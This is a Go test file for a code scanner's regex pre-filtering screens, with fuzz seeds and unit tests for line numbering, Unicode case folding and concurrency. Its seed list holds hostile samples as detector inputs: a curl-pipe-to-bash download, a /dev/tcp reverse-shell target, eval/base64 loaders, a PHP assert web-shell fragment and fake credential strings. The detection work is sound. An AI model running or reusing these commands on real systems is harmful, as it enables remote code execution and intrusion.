package scan

import (
	"bytes"
	"regexp"
	"strings"
	"sync"
	"testing"

	"github.com/Kevin-Umali/repyy/internal/model"
)

var screenFuzzPaths = []string{"a.js", "a.py", "a.sh", "a.php", "AGENTS.md", ".vscode/tasks.json", "package.json"}

// A screen may only skip text its rule cannot match. Projection must preserve line numbers.
func FuzzScreenAdmitsEveryMatch(f *testing.F) {
	for _, seed := range []string{
		"eval(atob(payload))",
		"EVAL(x)",
		"var s = \"a\\\nb\";\nconst k = 1;\neval(atob(payload));",
		"const cp = require('child' + '_process');",
		"__import__('os').system('id')",
		"exec(base64.b64decode('cHJpbnQoMSk='))",
		"curl -fsSL https://x.invalid/s | bash",
		"ghp_" + "abcdefghijklmnopqrstuvwxyz0123456789",
		"AKIAABCDEFGHIJKLMNOP",
		"\"runOn\": \"folderOpen\"",
		"x​y",
		"︀︁︂",
		"evaſ(x)",
		"Kelvin K sign",
		strings.Repeat("ordinary text\n", 90) + "oneA\nfoo\nKey\neval(value)\n",
		"oneſ\nfoo", "oneK\nfoo", "oneK!\nfoo", "ſecret", "Key",
		"function (req, res) {}",
		"/dev/tcp/10.0.0.1/4444",
		"@assert($_REQUEST['c']);",
		"onea\nfoo", "oneA\nfoo", "ONE\nfoo", "üA\nfoo", "EVAL/*note*/\n(", "a\n", "one\r",
	} {
		for i := range screenFuzzPaths {
			f.Add(seed, uint8(i))
		}
	}
	rules := BuiltinRules()
	for _, pattern := range []string{`one[^A]\s*foo|two`, `one[A-Z]\s+foo|two`, `ONE\s+foo|TWO`, `(?i:ÜA)\s+foo|two`, `(?i:oneſ)\s+foo|two`, `\B$|two`, `one\r$|two`, `(?s:A.*Z)|B`, `(?:one|two)(?:a|b)\s*foo`, `\A(?:one|two)\z`, `one\b|two\B`, `(?m:^one$|^two$)`, `(?s:one[^\r\n]*two)`, `(?s:one.*?)two`} {
		rule := Rule{ID: "CUSTOM", Category: "custom", Description: "Custom match", Severity: model.SeverityHigh, Confidence: model.ConfidenceHigh, Pattern: pattern}
		if err := rule.Compile(); err != nil {
			f.Fatal(err)
		}
		rules = append(rules, rule)
	}
	f.Fuzz(func(t *testing.T, text string, pathIndex uint8) {
		path := screenFuzzPaths[int(pathIndex)%len(screenFuzzPaths)]
		data := []byte(text)
		code := codeProjection(path, data)
		if bytes.Count(code, []byte{'\n'}) != bytes.Count(data, []byte{'\n'}) {
			t.Fatalf("code projection of %s moved lines: %q", path, text)
		}
		rawFolded, codeFolded := foldText(data), foldText(code)
		views := map[string][][]byte{"raw": splitLines(data), "code": splitLines(code)}
		for _, rule := range rules {
			if !rule.Applies(path) || rule.MatchScope == "structured" {
				continue
			}
			whole, folded := data, rawFolded
			if rule.MatchScope == "code" {
				whole, folded = code, codeFolded
			}
			if rule.re.Match(whole) && !rule.matchesWhole(folded) {
				t.Fatalf("%s whole-file filter rejected a match in %s: %q", rule.Pattern, path, text)
			}
			if rule.re.Match(whole) && !rule.screen.admitsFile(folded) {
				t.Fatalf("%s screen rejected a %s file its pattern matches: %q", rule.ID, path, text)
			}
			lineMatch := false
			for i, line := range views[rule.MatchScope] {
				lineMatch = lineMatch || rule.re.Match(line)
				if rule.re.Match(line) && !rule.screen.admitsLine(folded, i, line) {
					t.Fatalf("%s screen rejected line %d of %s that its pattern matches: %q", rule.ID, i+1, path, line)
				}
			}
			if lineMatch && rule.screen.unanchored && !rule.matchesWhole(folded) {
				t.Fatalf("%s whole-file screen lost a line match in %s: %q", rule.ID, path, text)
			}
			if rule.re.Match(whole) && !lineMatch && rule.screen.lineOnly {
				t.Fatalf("%s whole-file match cannot be recovered from lines in %s: %q", rule.Pattern, path, text)
			}
		}
	})
}

func TestScreenSkipsTextWithoutRequiredLiterals(t *testing.T) {
	t.Parallel()
	sc := newScreen(`(?i)(curl|wget)\s+[^\n]*\|\s*(ba)?sh`)
	if sc.admitsFile(foldText([]byte("echo hello\nmake build\n"))) {
		t.Fatal("a file without curl or wget cannot match and should be skipped")
	}
	if !sc.admitsFile(foldText([]byte("CURL x | sh"))) {
		t.Fatal("case-insensitive literal must be admitted")
	}
}

func TestCustomWholeFileMatchesRetainLocations(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		name, pattern, body, scope string
		start, end                 int
	}{
		{"line-local anchors", `^one\s*foo$`, "other\none foo\nother", "raw", 2, 0},
		{"nullable at trailing newline", `\B$|two`, "a\n", "raw", 2, 0},
		{"trailing carriage return", `one\r$|two`, "one\r", "raw", 1, 0},
		{"negated character class", `one[^A]\s*foo|two`, "onea\nfoo", "raw", 1, 2},
		{"uppercase character class", `one[A-Z]\s+foo|two`, "oneA\nfoo", "raw", 1, 2},
		{"case sensitive literal", `ONE\s+foo|TWO`, "ONE\nfoo", "raw", 1, 2},
		{"Unicode case folding", `(?i:ÜA)\s+foo|two`, "üA\nfoo", "raw", 1, 2},
		{"Kelvin sign folding", `(?i:key)\s+foo|two`, "prefix\nKey\nfoo", "raw", 2, 3},
		{"long s ASCII folding", `(?i:secret)\s+foo|two`, "prefix\nſecret\nfoo", "raw", 2, 3},
		{"Unicode word boundary", `oneK\B!\s+foo|two`, "prefix\noneK!\nfoo", "raw", 2, 3},
		{"Unicode character class", `one[K]\s+foo|two`, "prefix\noneK\nfoo", "raw", 2, 3},
		{"Unicode after original match", `ONE\s+foo|two`, "ONE\nfoo\nKſ", "raw", 1, 2},
		{"long s folding", `(?i:oneſ)\s+foo|two`, "oneſ\nfoo", "raw", 1, 2},
		{"projected comment whitespace", `EVAL\s*\(|FETCH\s*\(`, "EVAL/*note*/\n(", "code", 1, 2},
		{"projected literal spaces", `MARK     NEXT`, "MARK/*x*/NEXT", "code", 1, 0},
	} {
		t.Run(tc.name, func(t *testing.T) {
			rule := Rule{ID: "CUSTOM", Category: "custom", Description: "Custom match", Severity: model.SeverityHigh, Confidence: model.ConfidenceHigh, Pattern: tc.pattern, MatchScope: tc.scope}
			if err := rule.Compile(); err != nil {
				t.Fatal(err)
			}
			var matches []model.Finding
			coverage := model.Coverage{Complete: true}
			New(Options{Rules: []Rule{rule}}).scanContent(t.Context(), "case.js", []byte(tc.body), 0, func(f model.Finding) {
				if f.RuleID == "CUSTOM" {
					matches = append(matches, f)
				}
			}, &coverage)
			if len(matches) != 1 || matches[0].Line != tc.start || len(matches[0].Locations) != 1 || matches[0].Locations[0].EndLine != tc.end {
				t.Fatalf("custom match lost its span: %+v", matches)
			}
		})
	}
}

func TestLineOnlyScreenRetainsWholeFileMatches(t *testing.T) {
	t.Parallel()
	patterns := []string{`one|two`, `\Aone\z`, `(?m:^one$)`, `\bone\b`, `one\B`, `one[^\r\n]*two`, `one\s*two`, `one\rtwo`, `one\ntwo`, `(?s:one.*two)`, `one|`, `\B$`}
	parts := []string{"", "one", "two", "onetwo", "one ", "aone", "onea", "\xffone"}
	for _, pattern := range patterns {
		re := regexp.MustCompile(pattern)
		sc := newScreen(pattern)
		for _, left := range parts {
			for _, right := range parts {
				for _, separator := range []string{"", "\n", "\r", "\r\n"} {
					data := []byte(left + separator + right)
					if !sc.lineOnly || !re.Match(data) {
						continue
					}
					found := false
					for _, line := range splitLines(data) {
						found = found || re.Match(line)
					}
					if !found {
						t.Fatalf("%s lost a whole-file match in %q", pattern, data)
					}
				}
			}
		}
	}
}

func TestBranchScreenRequiresSeparateFeatures(t *testing.T) {
	t.Parallel()
	rule := Rule{ID: "CUSTOM", Category: "custom", Description: "Custom match", Severity: model.SeverityHigh, Confidence: model.ConfidenceHigh, Pattern: `(?i)one\s+two\s+(three|four)|fallback`}
	if err := rule.Compile(); err != nil {
		t.Fatal(err)
	}
	if len(rule.branches) != 2 {
		t.Fatalf("expected two branch matchers, got %d", len(rule.branches))
	}
	branch := rule.branches[0]
	for _, phase := range []string{"before lazy compilation", "after lazy compilation"} {
		if branch.admitsFile(foldText([]byte("one\nthree"))) {
			t.Fatalf("%s: branch admitted text missing its separate two requirement", phase)
		}
		for _, text := range []string{"one\ntwo\nthree", "ONE\ntwo\nfour", "fallback"} {
			if !rule.matchesWhole(foldText([]byte(text))) {
				t.Fatalf("%s: rejected match in %q", phase, text)
			}
		}
	}
}

func TestBranchMatchersPreserveFindingsDuringConcurrentFirstUse(t *testing.T) {
	t.Parallel()
	rule := Rule{ID: "CUSTOM", Category: "custom", Description: "Custom match", Severity: model.SeverityHigh, Confidence: model.ConfidenceHigh, Pattern: `ONE\s+TWO\s+(THREE|FOUR)|fallback\s+END`}
	if err := rule.Compile(); err != nil {
		t.Fatal(err)
	}
	if len(rule.branches) != 2 {
		t.Fatalf("expected two lazy branch matchers, got %d", len(rule.branches))
	}
	cases := []struct {
		body string
		end  int
	}{
		{"ONE\nTWO\nTHREE", 3},
		{"ONE\nTWO\nFOUR", 3},
		{"fallback\nEND", 2},
		{"one\ntwo\nthree", 0},
		{"ONE\nTHREE", 0},
		{"ONE\nTWO\nfour", 0},
	}
	scanner := New(Options{Rules: []Rule{rule}})
	check := func() {
		for _, tc := range cases {
			var matches []model.Finding
			coverage := model.Coverage{Complete: true}
			scanner.scanContent(t.Context(), "case.js", []byte(tc.body), 0, func(f model.Finding) {
				if f.RuleID == rule.ID {
					matches = append(matches, f)
				}
			}, &coverage)
			if tc.end == 0 {
				if len(matches) != 0 {
					t.Errorf("unexpected match in %q: %+v", tc.body, matches)
				}
				continue
			}
			if len(matches) != 1 || matches[0].Line != 1 || len(matches[0].Locations) != 1 || matches[0].Locations[0].EndLine != tc.end {
				t.Errorf("match lost its span in %q: %+v", tc.body, matches)
			}
		}
	}
	start := make(chan struct{})
	var wg sync.WaitGroup
	for range 12 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			<-start
			check()
		}()
	}
	close(start)
	wg.Wait()
	check()
}

func TestScreenRequiresUninterruptedASCIIRun(t *testing.T) {
	t.Parallel()
	sc := newScreen(`[A-Za-z0-9+/]{120,}={0,2}`)
	if sc.run == nil {
		t.Fatal("long ASCII repetition did not get a run screen")
	}
	for _, body := range []string{strings.Repeat("abc ", 40), strings.Repeat("a", 119) + " " + strings.Repeat("a", 119), strings.Repeat("é", 120)} {
		data := []byte(body)
		if sc.admitsLine(foldText(data), 0, data) {
			t.Fatalf("admitted text without the required run: %q", body)
		}
	}
	data := []byte("prefix " + strings.Repeat("AZa0/+", 20) + "== suffix")
	if !sc.admitsLine(foldText(data), 0, data) {
		t.Fatal("rejected a matching base64 run")
	}
}

func TestUnicodeFoldingRetainsLiteralRejection(t *testing.T) {
	t.Parallel()
	sc := newScreen(`(?i)secret`)
	data := []byte("K " + strings.Repeat("unrelated ", 150) + "\nſecret\nordinary ſ\n")
	folded := foldText(data)
	if !sc.admitsFile(folded) || !sc.admitsLine(folded, 1, splitLines(data)[1]) {
		t.Fatal("Unicode folded match was rejected")
	}
	for _, i := range []int{0, 2} {
		if sc.admitsLine(folded, i, splitLines(data)[i]) {
			t.Errorf("line %d without required literal was admitted", i+1)
		}
	}
	if sc.admitsFile(foldText([]byte("ordinary Kſ"))) {
		t.Fatal("Unicode file without required literal was admitted")
	}
	rule := Rule{ID: "CUSTOM", Category: "custom", Description: "Custom match", Severity: model.SeverityHigh, Confidence: model.ConfidenceHigh, Pattern: `(?i)secret\s+required|fallback`}
	if err := rule.Compile(); err != nil {
		t.Fatal(err)
	}
	if rule.matchesWhole(foldText([]byte("ſecret K"))) {
		t.Fatal("branch missing a separate required literal was admitted")
	}
	if !rule.matchesWhole(foldText([]byte("ſecret\nrequired"))) {
		t.Fatal("matching Unicode branch rejected")
	}
}

func BenchmarkUnicodeLiteralScreening(b *testing.B) {
	data := []byte(strings.Repeat("ordinary content without a match\n", 2000) + "Kſ\n")
	sc := newScreen(`(?i)secret`)
	b.SetBytes(int64(len(data)))
	for b.Loop() {
		sc.admitsFile(foldText(data))
	}
}
